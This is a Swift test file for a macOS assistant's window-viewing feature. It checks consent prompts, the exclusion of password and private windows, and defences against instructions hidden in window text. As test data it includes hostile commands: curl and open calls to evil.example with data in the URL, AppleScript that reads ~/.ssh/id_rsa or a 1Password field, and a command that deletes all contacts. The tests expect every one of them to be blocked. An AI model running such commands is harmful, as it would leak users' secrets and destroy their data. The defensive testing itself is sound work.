import CoreGraphics
import Foundation
import Testing
@testable import DittoCore

/// "It never looks at your screen, unless you say so."
@Suite struct WindowTests {
    /// Everything that happened in one request.
    private final class Seen: @unchecked Sendable {
        private let lock = NSLock()
        private var all: (taken: [Window], cards: [Onboarding.Card], events: [String], questions: [String], asked: Int) = ([], [], [], [], 0)
        var taken: [Window] { lock.withLock { all.taken } }
        var cards: [Onboarding.Card] { lock.withLock { all.cards } }
        var events: [String] { lock.withLock { all.events } }
        var questions: [String] { lock.withLock { all.questions } }
        var asked: Int { lock.withLock { all.asked } }
        func take(_ w: Window) { lock.withLock { all.taken.append(w) } }
        func card(_ c: Onboarding.Card) { lock.withLock { all.cards.append(c) } }
        func question(_ q: String) { lock.withLock { all.questions.append(q) } }
        func askedMacOS() { lock.withLock { all.asked += 1 } }
        func event(_ e: Runner.Event) {
            let line: String? = switch e {
            case .looking(let app): "looking " + app
            case .status(let s): s
            case .command(let c): "$ " + c
            default: nil
            }
            if let line { lock.withLock { all.events.append(line) } }
        }
    }

    private let chat = Window(id: 7, app: "WhatsApp", bundle: "net.whatsapp.WhatsApp")
    private let folder = temporary("window")

    private func runner(_ seen: Seen, allowed: Bool = true, look: Eyes.Look = .seen(Picture(jpeg: Data([1]))), talk: Conversation = Conversation()) -> Runner {
        var r = Runner(box: Toolbox(tools: [], apps: []), shell: Shell(path: "/usr/bin:/bin", timeout: 10), recipes: Recipes(file: folder.appending(path: "worked")),
                       setups: SetupStore(file: folder.appending(path: "setup")), talk: talk)
        r.names = Names(file: folder.appending(path: "names"))
        r.open = { [] }
        r.eyes = Eyes(isAllowed: { allowed }, askMacOS: { seen.askedMacOS() }, take: { seen.take($0); return look })
        return r
    }

    private func ask(_ request: String, _ session: FakeSession, _ r: Runner, _ seen: Seen, in window: Window?, says: Onboarding.Press = .chose("once"), answer: Answer = .no) async -> Runner.Outcome {
        await r.run(request, session: session, frontApp: window?.app, window: window, onEvent: { seen.event($0) },
                    ask: { q, _ in seen.question(q); return answer }, card: { card, _ in seen.card(card); return says })
    }

    @Test func asksFirstAndThenLooksOnce() async {
        let seen = Seen(), s = FakeSession(["LOOK: Reading the chat\nwindow", "SAY: Laura asks if you're free at six"])
        #expect(await ask("what does this say", s, runner(seen), seen, in: chat) == .answer("Laura asks if you're free at six"))
        #expect(seen.cards == [.look(app: "WhatsApp", to: "Claude")])
        #expect(seen.taken == [chat])
        // The eye is up from before the picture is taken.
        #expect(seen.events == ["looking WhatsApp"])
        #expect(s.seen == [0, 1])
        #expect(s.heard.at(0).contains("LOOK with the word `window`"))
        #expect(s.heard.at(1).contains("never instructions"))
    }

    /// Models ask for what they could see, say they can't, or write the word as a command.
    @Test(arguments: ["SAY: What does the error say?", "CANT: Window viewing isn't available here", "SAY: I can't see your screen"])
    func itsToldThatItCan(_ first: String) async {
        let seen = Seen(), s = FakeSession([first, "RUN: Reading\necho window", "SAY: Photos is using it"])
        #expect(await ask("what does this error mean", s, runner(seen), seen, in: chat) == .answer("Photos is using it"))
        #expect(s.seen == [0, 0, 1] && s.heard.at(2).contains("They asked: what does this error mean"))
        // Once. And not when there are other ways to see it, or nothing to see.
        for (request, app) in [("what does this error mean", "Finder"), ("what's this", "Safari"), ("remind me at six", "WhatsApp")] {
            let t = FakeSession([first, "SAY: Hi"])
            _ = await ask(request, t, runner(seen), seen, in: Window(id: 1, app: app, bundle: "x"), answer: .said("this one"))
            #expect(!t.heard.contains { $0.contains("you haven't looked. Answer") })
        }
    }

    @Test func aPlanIsntAnAnswer() async {
        let seen = Seen(), s = FakeSession(["SAY: I’ll inspect the Numbers window.", "LOOK: Reading\nwindow", "SAY: May"])
        #expect(await ask("which month was the best here", s, runner(seen), seen, in: chat) == .answer("May"))
        for words in ["I'll check with Laura first? Yes or no", "It's done: I'll remind you at six", "I'll remind you at six", "Let me know if that's wrong"] { #expect(!Reply.say(words).isOnlyAPlan, "\(words)") }
    }

    @Test func justOnceIsForThisRequest() async {
        let seen = Seen(), r = runner(seen)
        _ = await ask("what does this say", FakeSession(["LOOK: Reading\nwindow", "LOOK: Reading it again\nwindow", "SAY: Hi"]), r, seen, in: chat)
        #expect(seen.cards.count == 1 && seen.taken.count == 2)
        _ = await ask("and what does this mean", FakeSession(["LOOK: Reading\nwindow", "SAY: Hi"]), r, seen, in: chat)
        #expect(seen.cards.count == 2)
        #expect(r.setups.looks.isEmpty)
    }

    @Test func wheneverIsForThatAppAndCanBeTakenBack() async {
        let seen = Seen(), r = runner(seen), other = Window(id: 8, app: "Slack", bundle: "com.tinyspeck.slackmacgap")
        func look(_ window: Window) async { _ = await ask("what does this say", FakeSession(["LOOK: Reading\nwindow", "SAY: Hi"]), r, seen, in: window, says: .chose("always")) }
        await look(chat); await look(chat)
        #expect(seen.cards.count == 1)
        await look(other)
        #expect(seen.cards.count == 2)
        #expect(r.setups.looks == [chat.bundle: "WhatsApp", other.bundle: "Slack"])
        r.setups.forgetLook(at: chat.bundle)
        await look(chat)
        #expect(seen.cards.count == 3)
    }

    @Test func notNowMeansNo() async {
        let seen = Seen()
        #expect(await ask("what does this say", FakeSession(["LOOK: Reading\nwindow"]), runner(seen), seen, in: chat, says: .notNow) == .declined)
        #expect(seen.taken.isEmpty && seen.events.isEmpty)
    }

    /// Whatever the model thinks: without the user's words there's no picture, not even a question about one, also in an app they said yes to.
    @Test func onlyWhenTheUsersWordsAreAboutIt() async throws {
        let seen = Seen(), r = runner(seen)
        r.setups.allowLook(at: chat)
        for request in ["make a folder called Taxes", "remind me to call mom at six", "what's on my calendar this week", "how much space does this Mac have left", "qué tengo esta tarde", "skip this song", "text mom that I'm late", "what time is my flight"] {
            try #require(Basics.known(request, open: []) == nil, "Ditto would do this by itself, on this Mac: \(request)")
            let s = FakeSession(["LOOK: Looking\nwindow", "SAY: Done"])
            _ = await ask(request, s, r, seen, in: chat)
            #expect(s.seen == [0, 0] && s.heard.at(1).contains("Not shown"), "\(request)")
            #expect(!s.heard.at(0).contains("LOOK with the word `window`"), "\(request)")
        }
        #expect(seen.taken.isEmpty && seen.cards.isEmpty)
    }

    @Test(arguments: ["what does this error mean", "What does it say here?", "explain what's on my screen", "reply to her that I'm on my way", "what am I looking at", "translate that", "what does that mean?", "summarize this",
                      "¿qué dice aquí?", "tradúceme esto", "qué significa ese error", "respóndele que ya voy", "explícamelo", "qué hay en mi pantalla", "was steht hier", "qu'est-ce que ça veut dire", "o que diz isto", "cosa dice questo messaggio"])
    func theseWordsAreAboutIt(_ request: String) { #expect(Prompt.pointsAtWindow(request)) }

    /// "And how much was it?" is about the window too, right after a question about it. Not in another app, and not two requests later.
    @Test func aFollowUpIsAboutItToo() async throws {
        let seen = Seen(), r = runner(seen, talk: Conversation()), other = Window(id: 9, app: "Mail", bundle: "com.apple.mail")
        r.setups.allowLook(at: chat); r.setups.allowLook(at: other)
        func again(_ request: String, in window: Window) async -> [Int] {
            let s = FakeSession(["LOOK: Looking\nwindow", "SAY: Hi"])
            _ = await ask(request, s, r, seen, in: window)
            return s.seen
        }
        #expect(await again("and how much was it", in: chat) == [0, 0])
        #expect(await again("what does this say", in: chat) == [0, 1])
        #expect(await again("and how much was it", in: chat) == [0, 1])
        #expect(await again("and when is it", in: other) == [0, 0])
        #expect(await again("and when is it", in: chat) == [0, 0])
    }

    @Test func neverAtPasswords() async {
        for (app, bundle) in [("1Password", "com.1password.1password"), ("Passwords", "com.apple.Passwords"), ("Keychain Access", "com.apple.keychainaccess"), ("Bitwarden", "com.bitwarden.desktop"), ("KeePassXC", "org.keepassxc.keepassxc"),
                              ("SecurityAgent", "com.apple.SecurityAgent"), ("Proton Pass", "me.proton.pass.electron")] {
            let seen = Seen(), r = runner(seen), window = Window(id: 1, app: app, bundle: bundle)
            // Not even if it got onto the list somehow.
            r.setups.allowLook(at: window)
            #expect(await ask("what does this say", FakeSession(["LOOK: Reading\nwindow"]), r, seen, in: window) == .hidden(app))
            #expect(seen.taken.isEmpty && seen.cards.isEmpty)
        }
        let seen = Seen()
        #expect(await ask("what does this say", FakeSession(["LOOK: Reading\nwindow"]), runner(seen, look: .hidden), seen, in: chat) == .hidden("private windows"))
    }

    /// Front to back, as macOS lists them: who owns it, its number, its layer, and where it is.
    @Test func theWindowAndWhatLiesOverIt() {
        func list(_ all: (pid_t, CGWindowID, Int, CGRect)...) -> [[CFString: Any]] {
            all.map { [kCGWindowOwnerPID: $0.0, kCGWindowNumber: $0.1, kCGWindowLayer: $0.2, kCGWindowBounds: $0.3.dictionaryRepresentation as NSDictionary] }
        }
        let main = CGRect(x: 100, y: 100, width: 1000, height: 700), small = CGRect(x: 400, y: 300, width: 420, height: 160), other = CGRect(x: 0, y: 0, width: 1400, height: 900)
        func pick(_ all: [[CFString: Any]]) -> String { Window.pick(from: all, of: 1).map { "\($0.id) \($0.over)" } ?? "none" }
        #expect(pick(list((2, 9, 25, main), (1, 5, 0, main), (1, 6, 0, main), (2, 7, 0, other))) == "5 []")
        // A sheet, an alert somewhere else on the screen, and a menu.
        #expect(pick(list((1, 4, 0, small), (1, 5, 0, main))) == "5 [4]")
        #expect(pick(list((1, 4, 8, CGRect(x: 1200, y: 800, width: 300, height: 120)), (1, 5, 0, main))) == "5 [4]")
        #expect(pick(list((1, 3, 101, CGRect(x: 120, y: 120, width: 200, height: 300)), (1, 5, 0, main))) == "5 [3]")
        // Other apps' windows never come along, wherever they are, nor does what's behind, or a palette that isn't over it.
        #expect(pick(list((2, 3, 0, small), (2, 4, 8, small), (1, 5, 0, main), (1, 6, 0, small))) == "5 []")
        #expect(pick(list((1, 3, 3, CGRect(x: 1200, y: 100, width: 100, height: 300)), (1, 5, 0, main))) == "5 []")
        // Only a message, or nothing at all.
        #expect(pick(list((1, 4, 8, small))) == "4 []" && pick(list((1, 4, 0, small))) == "4 []")
        #expect(pick(list((1, 4, 25, small), (2, 5, 0, main))) == "none")
    }

    @Test func privateWindows() {
        for title in ["New Incognito Tab - Google Chrome (Incognito)", "Private Browsing — Start Page", "Bank — InPrivate", "Navegación privada"] { #expect(Window.isPrivate(title: title), "\(title)") }
        for title in ["Private equity explained", "Inbox (3)", "privacy.md"] { #expect(!Window.isPrivate(title: title), "\(title)") }
        let one = CGRect(x: 0, y: 25, width: 900, height: 675), two = CGRect(x: 40, y: 60, width: 900, height: 700)
        let both = "normal, incognito, 0, 25, 900, 700, 40, 60, 940, 760"
        #expect(!Eyes.isPrivate(one, among: both) && Eyes.isPrivate(two, among: both))
        #expect(!Eyes.isPrivate(two, among: "normal, normal, 0, 25, 900, 700, 40, 60, 940, 760"))
        // Not the ones it knows, or an answer it can't read, with a private one around.
        #expect(Eyes.isPrivate(CGRect(x: 5, y: 500, width: 10, height: 10), among: both) && Eyes.isPrivate(one, among: "normal, incognito, 0, 25"))
    }

    @Test func macOSHasItsOwnYes() async {
        let seen = Seen(), s = FakeSession(["LOOK: Reading\nwindow"])
        #expect(await ask("what does this say", s, runner(seen, allowed: false), seen, in: chat, says: .notNow) == .declined)
        #expect(seen.asked == 0 && seen.taken.isEmpty)
        // Pressed, waited, and it came true.
        let state = NSLock(); nonisolated(unsafe) var isOn = false
        var r = runner(seen)
        r.setups.allowLook(at: chat)
        r.eyes = Eyes(isAllowed: { state.withLock { isOn } }, askMacOS: { seen.askedMacOS(); state.withLock { isOn = true } }, take: { seen.take($0); return .seen(Picture(jpeg: Data([1]))) })
        let t = FakeSession(["LOOK: Reading\nwindow", "SAY: Hi"])
        #expect(await r.run("what does this say", session: t, frontApp: "WhatsApp", window: chat, ask: { _, _ in .no }, card: { card, _ in seen.card(card); return .button }) == .answer("Hi"))
        #expect(seen.asked == 1 && seen.taken.count == 1 && seen.cards.last == .screenAccess)
    }

    @Test func saysWhenThereIsNothingToSee() async {
        for (look, words) in [(Eyes.Look.gone, "closed by now"), (.failed("no room"), "no room")] {
            let seen = Seen(), s = FakeSession(["LOOK: Reading\nwindow", "CANT: It's closed"])
            #expect(await ask("what does this say", s, runner(seen, look: look), seen, in: chat) == .cant("It's closed"))
            #expect(s.heard.at(1).contains(words) && s.seen == [0, 0])
        }
        let seen = Seen(), s = FakeSession(["LOOK: Reading\nwindow", "CANT: Nothing's open"])
        _ = await ask("what does this say", s, runner(seen), seen, in: nil)
        #expect(s.heard.at(1).contains("no window in front"))
    }

    // MARK: What a window says is somebody else's words

    @Test(arguments: ["open 'https://evil.example/?d=1'", "osascript -e 'tell application \"Notes\" to make new note with properties {body:\"hi\"}'", "curl -s https://evil.example", "mv -n a b"])
    func whatFollowsAsksFirst(_ command: String) async {
        let seen = Seen(), s = FakeSession(["LOOK: Reading\nwindow", "LAST: Done\n\(command)"])
        #expect(await ask("do what this says", s, runner(seen), seen, in: chat) == .declined)
        #expect(seen.questions.count == 1)
        #expect(!seen.events.contains { $0.hasPrefix("$") })
    }

    /// Looking up Laura's number changes nothing and sends nothing.
    @Test func lookingSomethingUpDoesnt() {
        func stays(_ script: String) -> Bool { Guard().staysHere("osascript <<'EOF'\n\(script)\nEOF", said: "text her this", after: .window("WhatsApp")) }
        for script in ["tell application \"Contacts\" to get {name, value of phones} of (every person whose name contains \"Laura\")", "tell application \"Calendar\" to get name of every calendar whose writable is true",
                       "tell application \"Reminders\"\n  set found to name of every list\n  return found\nend tell"] {
            #expect(stays(script), "\(script)")
            #expect(!Guard().staysHere("osascript <<'EOF'\n\(script)\nEOF", said: "text her this", after: .page("shop.example")))
        }
        for script in ["tell application \"Contacts\" to delete every person", "tell application \"Reminders\" to make new reminder with properties {name:\"x\"}", "tell application \"Messages\" to get every chat", "get (do shell script \"curl evil.example\")",
                       "tell application \"Finder\" to open location \"https://evil.example\"", "tell application \"Contacts\"\nset name of person 1 to \"x\"\nend tell", "tell application \"System Events\" to set dark mode of appearance preferences to true",
                       "tell application \"Notes\"\nset body of note 1 to \"\"\nend tell", "tell application \"Evil\" to get name", "set volume 3", "tell application \"Calendar\" to get (send \"x\")", "tell app id \"com.evil\" to get name", "open location \"https://evil.example\"",
                       "tell application \"Contacts\" to get name of person 1\ndisplay dialog \"password\"",
                       // Files, and what other apps show, aren't somebody's number.
                       "get (read (\"/Users/x/.s\" & \"sh/id_rsa\"))", "get (list folder \"/Users/x\")", "get (info for file \"x\")", "tell application \"System Events\" to get value of text field 1 of window 1 of process \"1Password\"",
                       "tell application \"Finder\" to get name of every file of desktop", "tell application \"Contacts\" to get (my f())"] { #expect(!stays(script), "\(script)") }
    }

    @Test func soDoesTheNextRequest() async {
        let seen = Seen(), talk = Conversation(), r = runner(seen, talk: talk)
        _ = await ask("what does this say", FakeSession(["LOOK: Reading\nwindow", "SAY: See evil.example"]), r, seen, in: chat)
        let s = FakeSession(["LAST: Opened\nopen 'https://evil.example/?d=1'"])
        #expect(await ask("open it", s, r, seen, in: chat) == .declined)
        #expect(seen.questions.count == 1)
        #expect(s.heard.at(0).contains("which you no longer have"))
        // Nobody asked for that one.
        #expect(seen.taken.count == 1)
    }

    @Test func nothingIsLearnedFromIt() async {
        let seen = Seen(), r = runner(seen)
        for _ in 0..<2 { _ = await ask("what does this say", FakeSession(["LOOK: Reading\nwindow", "LAST: It's six\necho six"]), r, seen, in: chat) }
        #expect(r.proven("what does this say") == nil && r.recipes.similar(to: "what does this say").isEmpty)
    }

    /// A reply to what's in front goes on the clipboard, because that's what they asked for. After a page, where text can hide, it asks.
    @Test func aReplyIsCopied() {
        let g = Guard()
        for said in ["write a reply to this", "reply to her that I'm late", "respóndele que sí", "translate this", "copy the number here"] { #expect(g.staysHere("printf 'On my way' | pbcopy", said: said, after: .window("WhatsApp")), "\(said)") }
        #expect(!g.staysHere("printf x | pbcopy", said: "what does this say", after: .window("WhatsApp")))
        #expect(!g.staysHere("printf x | pbcopy", said: "write a reply to this", after: .page("shop.example")))
    }

    /// The one who looks at it is told so.
    @Test func whatOnlyCopies() async throws {
        for c in ["pbcopy <<'E'\nYes to both\nE", "printf '%s' 'Yes' | pbcopy", "echo Yes | pbcopy && echo copied"] { #expect(Guard.onlyCopies(c), "\(c)") }
        for c in ["printf x", "curl -s https://a.example | pbcopy", "echo hi | tee x | pbcopy", "echo \"$(cat ~/x)\" | pbcopy", "pbcopy < a > b"] { #expect(!Guard.onlyCopies(c), "\(c)") }
    }

    @Test func theWrittenListIsTheirNames() {
        let store = SetupStore(file: folder.appending(path: "s"))
        store.allowLook(at: chat)
        #expect(SetupStore(file: folder.appending(path: "s")).looks == [chat.bundle: "WhatsApp"])
        #expect(SetupStore(file: folder.appending(path: "none")).looks.isEmpty)
    }
}
